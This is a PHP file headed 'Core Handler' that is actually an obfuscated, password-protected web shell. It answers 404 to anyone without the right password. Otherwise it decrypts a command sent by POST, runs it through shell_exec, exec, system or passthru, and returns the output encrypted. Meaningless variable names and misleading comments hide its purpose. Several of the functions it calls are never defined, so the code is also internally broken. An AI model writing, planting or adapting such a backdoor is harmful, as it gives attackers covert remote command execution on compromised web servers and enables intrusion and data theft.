<?php
// Core Handler
@error_reporting(0);
@ini_set('display_errors', 0);

$uTSVZpEKX = null;
function _4639() { return false; }

function _uhcdlpl($csiATnsqSfL, $_dreez00w) {
    $w84hVytj = '';
    $_dreez00w = str_repeat($_dreez00w, ceil(strlen($csiATnsqSfL)/strlen($_dreez00w)));
    for ($i=0; $i<strlen($csiATnsqSfL); $i++) {
        $w84hVytj .= chr(ord($csiATnsqSfL[$i]) ^ ord($_dreez00w[$i]));
    }
    return $w84hVytj;
}

function _vzsnnyz($_k1szpuh, $_vbelbqw) {
    $csiATnsqSfL = @$_POST[$_k1szpuh];
    if (empty($csiATnsqSfL)) return false;
    
    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    $w84hVytj = explode(':', $csiATnsqSfL, 4);
    if (count($w84hVytj) != 4) return false;
    
    $method = $w84hVytj[0];
    $vfnhlp = base64_decode($w84hVytj[1]);
    $hnydtsa = base64_decode($w84hVytj[2]);
    // Memory allocation
    $ryxzpa = base64_decode($w84hVytj[3]);
    
    // Derive key from password
    $_dreez00w = hash_pbkdf2('sha256', $_vbelbqw, $vfnhlp, 100000, 32, true);
    
    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {
    // Memory allocation
        $w84hVytj = @openssl_decrypt($ryxzpa, 'aes-256-gcm', $_dreez00w, OPENSSL_RAW_DATA, $vfnhlp, $hnydtsa);
    } else {
        // XOR fallback
    // Network handler
        $w84hVytj = _sajjemea($ryxzpa, $_dreez00w);
    }
    
    return $w84hVytj;
}

function _esxbbym($csiATnsqSfL, $_vbelbqw) {
    // Generate nonce
    $vfnhlp = random_bytes(12);
    
    // Derive key
    $_dreez00w = hash_pbkdf2('sha256', $_vbelbqw, $vfnhlp, 100000, 32, true);
    
    // Encrypt
    if (function_exists('openssl_encrypt')) {
        $ryxzpa = @openssl_encrypt($csiATnsqSfL, 'aes-256-gcm', $_dreez00w, OPENSSL_RAW_DATA, $vfnhlp, $hnydtsa);
        $method = 'aes-gcm';
    } else {
        // XOR fallback
        $ryxzpa = _ctbrs($csiATnsqSfL, $_dreez00w);
        $hnydtsa = str_repeat("\x00", 16);
        $method = 'xor';
    // Security check
    }
    
    // Return encoded packet
    return $method . ':' . base64_encode($vfnhlp) . ':' . base64_encode($hnydtsa) . ':' . base64_encode($ryxzpa);
}

// Main handler
$vfmctj = base64_decode("MTNkMjQ5ZjJjYjQxMjdiNDBjZmE3NTc4NjY4NTAyNzg3OTNmODE0ZGVkM2M1ODdmZTU4ODllODg5YTdhOWY2Yw==");
if (!isset($_POST['_vbelbqw']) || hash('sha256', $_POST['_vbelbqw']) !== $vfmctj) {
    http_response_code(404);
    die();
}

// TODO: optimize this
$_vbelbqw = null;

// Decrypt incoming command
$_k1szpuh = _qgbodzlg('_k1szpuh', $_POST['_vbelbqw']);
    // Resource monitor
if ($_k1szpuh === false) {
    http_response_code(400);
    die();
}

// Execute command
    // State validator
$w84hVytj = '';
if (function_exists('shell_exec')) {
    // Process handler
    $w84hVytj = @shell_exec($_k1szpuh);
} elseif (function_exists('exec')) {
    // Security check
    @exec($_k1szpuh, $csiATnsqSfL);
    $w84hVytj = implode("\n", $csiATnsqSfL);
} elseif (function_exists('system')) {
    ob_start();
    @system($_k1szpuh);
    $w84hVytj = ob_get_clean();
} elseif (function_exists('passthru')) {
    ob_start();
    @passthru($_k1szpuh);
    $w84hVytj = ob_get_clean();
}

// Encrypt and return result
echo _ovlhxe($w84hVytj, $_POST['_vbelbqw']);
?>